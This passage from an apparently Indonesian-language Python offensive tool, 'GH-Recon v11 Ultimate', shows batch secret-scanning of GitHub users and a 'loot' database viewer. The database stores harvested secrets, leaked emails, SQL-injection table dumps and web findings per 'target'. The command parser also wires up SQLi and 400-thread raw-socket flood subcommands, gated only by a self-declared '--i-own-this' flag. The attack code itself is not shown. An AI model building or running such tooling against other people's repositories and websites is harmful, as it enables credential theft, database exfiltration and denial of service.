        console.print(f"\n[bold cyan][{i}/{len(lines)}][/bold cyan] {owner}"
                      + (f"/{repo}" if repo else ""))
        try:
            u = fetch(f"{API}/users/{owner}", args.token)
            if not u:
                summary["fail"] += 1
                continue
            tid = db.upsert_target(u) if db else 0
            summary["ok"] += 1
            if args.command_type == "enum":
                repos = get_user_repos(owner, args.token, limit=args.limit)
                if db:
                    db.save_repos(tid, repos)
                    db.log_scan(owner, "batch-enum", len(repos))
                console.print(f"  -> {len(repos)} repos")
            elif args.command_type == "secrets":
                repos = ([fetch(f"{API}/repos/{owner}/{repo}", args.token)]
                         if repo else
                         get_user_repos(owner, args.token, limit=args.limit))
                repos = [r for r in repos if r]
                all_f = []
                for r in repos:
                    if r["fork"] and not args.include_forks:
                        continue
                    all_f.extend(scan_repo_for_secrets(
                        r["owner"]["login"], r["name"],
                        r["default_branch"], args.token))
                added = db.save_secrets(tid, all_f) if db else 0
                if db:
                    db.log_scan(owner, "batch-secrets", added)
                summary["secrets"] += added
                console.print(f"  -> {len(all_f)} findings ({added} baru)")
        except Exception as e:
            console.print(f"[red]Error: {e}[/red]")
            summary["fail"] += 1
    console.print(Panel.fit(
        f"OK: {summary['ok']}\nFail: {summary['fail']}\n"
        f"Secrets baru: {summary['secrets']}",
        title="Batch Summary",
    ))
    if db:
        db.close()


# ===================== LOOT COMMAND =====================
def cmd_loot(args):
    db = init_db(args)
    if not db:
        console.print("[red]db.py tidak ditemukan[/red]")
        return
    raw = getattr(args, "target", None)
    target_filter = raw.strip() if raw else None

    if args.action == "stats":
        s = db.stats()
        console.print(Panel.fit(
            "\n".join(f"[bold]{k:14}[/bold] {v}" for k, v in s.items()),
            title="Stats",
        ))

    elif args.action == "web":
        sql = ("SELECT target, scheme, host, port, status_code, server, title, "
               "findings_count, critical_count, high_count, scanned_at FROM web_loot")
        params = ()
        if target_filter:
            sql += " WHERE LOWER(target) LIKE ?"
            params = (f"%{target_filter.lower()}%",)
        sql += " ORDER BY scanned_at DESC"
        rows = db.query(sql, params)
        t = Table(title=f"Web Loot ({len(rows)})", box=box.ROUNDED)
        for col in ("Target", "Scheme", "Host", "Port", "Status",
                    "Server", "Title", "Findings", "Crit/High", "When"):
            t.add_column(col)
        for r in rows:
            t.add_row(r["target"], r["scheme"] or "-", r["host"] or "-",
                      str(r["port"]), str(r["status_code"]),
                      r["server"] or "-", (r["title"] or "-")[:30],
                      str(r["findings_count"]),
                      f"{r['critical_count']}/{r['high_count']}",
                      r["scanned_at"][:16])
        console.print(t)

    elif args.action == "web-findings":
        sql = ("SELECT target, severity, category, title, detail, url "
               "FROM web_findings")
        params = ()
        if target_filter:
            sql += " WHERE LOWER(target) LIKE ?"
            params = (f"%{target_filter.lower()}%",)
        sql += " ORDER BY id DESC LIMIT 100"
        rows = db.query(sql, params)
        t = Table(title=f"Web Findings ({len(rows)})", box=box.ROUNDED)
        for col in ("Target", "Severity", "Category", "Title", "Detail"):
            t.add_column(col)
        for r in rows:
            color = {"critical": "red", "high": "red", "medium": "yellow",
                     "low": "green", "info": "dim"}.get(r["severity"], "white")
            t.add_row(r["target"], f"[{color}]{r['severity']}[/{color}]",
                      r["category"], r["title"], (r["detail"] or "")[:60])
        console.print(t)

    elif args.action == "endpoints":
        sql = ("SELECT target, path, status_code, size, content_type "
               "FROM web_endpoints")
        params = ()
        if target_filter:
            sql += " WHERE LOWER(target) LIKE ?"
            params = (f"%{target_filter.lower()}%",)
        sql += " ORDER BY status_code, path"
        rows = db.query(sql, params)
        t = Table(title=f"Endpoints ({len(rows)})", box=box.ROUNDED)
        for col in ("Target", "Path", "Status", "Size", "Type"):
            t.add_column(col)
        for r in rows:
            t.add_row(r["target"], r["path"], str(r["status_code"]),
                      str(r["size"]), (r["content_type"] or "-")[:30])
        console.print(t)

    elif args.action == "dbdump":
        sql = ("SELECT target, endpoint, param, db_type, table_name, "
               "row_count, dumped_at FROM db_dump")
        params = ()
        if target_filter:
            sql += " WHERE LOWER(target) LIKE ?"
            params = (f"%{target_filter.lower()}%",)
        sql += " ORDER BY dumped_at DESC"
        rows = db.query(sql, params)
        t = Table(title=f"DB Dump ({len(rows)})", box=box.ROUNDED)
        for col in ("Target", "Endpoint", "Param", "DB", "Table", "Rows", "When"):
            t.add_column(col)
        for r in rows:
            t.add_row(r["target"], r["endpoint"], r["param"],
                      r["db_type"], r["table_name"],
                      str(r["row_count"]), r["dumped_at"][:16])
        console.print(t)

    elif args.action == "targets":
        rows = db.query(
            "SELECT username, name, followers, following, public_repos, "
            "scanned_at FROM targets ORDER BY scanned_at DESC")
        t = Table(title="Targets", box=box.ROUNDED)
        for col in ("Username", "Name", "Followers", "Following", "Repos", "Scanned"):
            t.add_column(col)
        for r in rows:
            t.add_row(r["username"], r["name"] or "-", str(r["followers"]),
                      str(r["following"]), str(r["public_repos"]),
                      r["scanned_at"][:16])
        console.print(t)

    elif args.action == "secrets":
        rows = db.query(
            "SELECT s.repo, s.file_path, s.secret_type, s.match_snippet, "
            "t.username FROM secrets s JOIN targets t ON t.id = s.target_id "
            "ORDER BY s.found_at DESC")
        t = Table(title=f"Secrets ({len(rows)})", box=box.ROUNDED)
        for col in ("Target", "Repo", "File", "Type", "Match"):
            t.add_column(col)
        for r in rows:
            t.add_row(r["username"], r["repo"], r["file_path"],
                      r["secret_type"], r["match_snippet"])
        console.print(t)

    elif args.action == "emails":
        rows = db.query(
            "SELECT t.username, e.email, e.source FROM emails e "
            "JOIN targets t ON t.id = e.target_id")
        t = Table(title=f"Emails ({len(rows)})", box=box.ROUNDED)
        for col in ("Target", "Email", "Source"):
            t.add_column(col)
        for r in rows:
            t.add_row(r["username"], r["email"], r["source"])
        console.print(t)

    elif args.action == "repos":
        rows = db.query(
            "SELECT t.username, r.name, r.language, r.stars, r.forks "
            "FROM repos r JOIN targets t ON t.id = r.target_id "
            "ORDER BY r.stars DESC")
        t = Table(title=f"Repos ({len(rows)})", box=box.ROUNDED)
        for col in ("Target", "Repo", "Language", "Stars", "Forks"):
            t.add_column(col)
        for r in rows:
            t.add_row(r["username"], r["name"], r["language"] or "-",
                      str(r["stars"]), str(r["forks"]))
        console.print(t)

    elif args.action == "export":
        data = {
            "exported_at": datetime.now().isoformat(),
            "targets": db.query("SELECT * FROM targets"),
            "repos": db.query("SELECT * FROM repos"),
            "secrets": db.query("SELECT * FROM secrets"),
            "emails": db.query("SELECT * FROM emails"),
            "web_loot": db.query("SELECT * FROM web_loot"),
            "web_findings": db.query("SELECT * FROM web_findings"),
            "web_endpoints": db.query("SELECT * FROM web_endpoints"),
            "db_dump": db.query("SELECT * FROM db_dump"),
        }
        out = args.output or "loot_export.json"
        Path(out).write_text(json.dumps(data, indent=2, default=str))
        console.print(f"[green]Exported ke {out}[/green]")

    elif args.action == "query":
        if not args.sql:
            console.print("[red]--sql wajib untuk action=query[/red]")
            return
        rows = db.query(args.sql)
        if not rows:
            console.print("[yellow]0 rows[/yellow]")
            return
        t = Table(box=box.ROUNDED)
        for col in rows[0].keys():
            t.add_column(col)
        for r in rows:
            t.add_row(*[str(v) for v in r.values()])
        console.print(t)

    elif args.action == "log":
        rows = db.query(
            "SELECT target, command, findings_count, scanned_at "
            "FROM scan_log ORDER BY scanned_at DESC LIMIT 50")
        t = Table(title="Log", box=box.ROUNDED)
        for col in ("Target", "Command", "Findings", "When"):
            t.add_column(col)
        for r in rows:
            t.add_row(r["target"], r["command"],
                      str(r["findings_count"]), r["scanned_at"][:16])
        console.print(t)

    elif args.action == "clear":
        for tbl in ("secrets", "emails", "repos", "targets", "scan_log",
                    "web_loot", "web_findings", "web_endpoints", "db_dump"):
            db.conn.execute(f"DELETE FROM {tbl}")
        db.conn.commit()
        console.print("[green]DB dibersihkan.[/green]")

    db.close()


# ===================== MAIN =====================
def main():
    p = argparse.ArgumentParser(
        description="GH-Recon v11 Ultimate - GitHub Recon + Self Web Audit + SQLi + Stress",
    )
    p.add_argument("--token", help="GitHub token")
    p.add_argument("--db", help="Path loot.db (default: loot.db)")
    sub = p.add_subparsers(dest="cmd", required=True)

    e = sub.add_parser("enum", help="Enumerasi user/repo")
    e.add_argument("username", help="Username, URL, atau owner/repo")
    e.set_defaults(func=cmd_enum)

    s = sub.add_parser("secrets", help="Scan secret di repo")
    s.add_argument("username")
    s.add_argument("--include-forks", action="store_true")
    s.set_defaults(func=cmd_secret_scan)

    em = sub.add_parser("emails", help="Email leak dari commits")
    em.add_argument("username")
    em.set_defaults(func=cmd_emails)

    sl = sub.add_parser("search", help="Search code di GitHub")
    sl.add_argument("query")
    sl.add_argument("--limit", type=int, default=20)
    sl.set_defaults(func=cmd_search)

    o = sub.add_parser("org", help="Enumerasi org")
    o.add_argument("org")
    o.set_defaults(func=cmd_org)

    d = sub.add_parser("dork", help="Generate Google dorks")
    d.add_argument("username")
    d.set_defaults(func=cmd_dork)

    b = sub.add_parser("batch", help="Batch mode dari file")
    b.add_argument("file", help="File .txt (1 target per baris)")
    b.add_argument("command_type", choices=["enum", "secrets"])
    b.add_argument("--limit", type=int, default=30)
    b.add_argument("--include-forks", action="store_true")
    b.set_defaults(func=cmd_batch)

    at = sub.add_parser("attack", help="Audit kuat website sendiri (http/https)")
    at.add_argument("url", help="URL website sendiri")
    at.add_argument("--i-own-this", action="store_true")
    at.set_defaults(func=cmd_attack)

    sq = sub.add_parser("sqli", help="DB audit / SQLi (website sendiri)")
    sq.add_argument("url", help="URL dengan parameter, contoh http://localhost:8000/item?id=1")
    sq.add_argument("--param", help="Nama parameter (comma-separated)")
    sq.add_argument("--i-own-this", action="store_true")
    sq.set_defaults(func=cmd_sqli)

    dn = sub.add_parser("down", help="Stress test website sendiri (raw socket)")
    dn.add_argument("url", help="URL website sendiri")
    dn.add_argument("--threads", type=int, default=400)
    dn.add_argument("--duration", type=int, default=30)
    dn.add_argument("--method", choices=["GET", "POST", "HEAD"], default="GET")
    dn.add_argument("--i-own-this", action="store_true")
    dn.set_defaults(func=cmd_down)

    lt = sub.add_parser("loot", help="Query loot DB")
    lt.add_argument("action", choices=[
        "stats", "targets", "repos", "secrets", "emails",
        "web", "web-findings", "endpoints", "dbdump",
        "export", "query", "log", "clear",
    ])
    lt.add_argument("--target", help="Filter: username atau URL http/https")
    lt.add_argument("--sql", help="Raw SQL")
    lt.add_argument("--output", help="Output file")
    lt.set_defaults(func=cmd_loot)

    args = p.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
